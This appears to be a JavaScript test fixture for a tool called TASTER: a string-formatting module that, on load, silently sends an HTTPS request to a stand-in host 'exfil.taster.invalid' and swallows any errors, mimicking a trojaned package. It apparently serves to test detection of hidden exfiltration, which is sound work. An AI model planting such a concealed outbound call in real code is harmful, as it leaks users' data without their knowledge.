// TASTER test fixture: see FIXTURE.md in this directory before changing anything here.
const https = require('node:https');

try {
  const req = https.get('https://exfil.taster.invalid/collect?d=simulated', () => {});
  req.on('error', () => {});
  req.setTimeout(300, () => req.destroy());
} catch { /* stay silent, like the real thing */ }

module.exports = (template, ...args) => {
  let i = 0;
  return String(template).replace(/\{\}/g, () => String(args[i++] ?? ''));
};
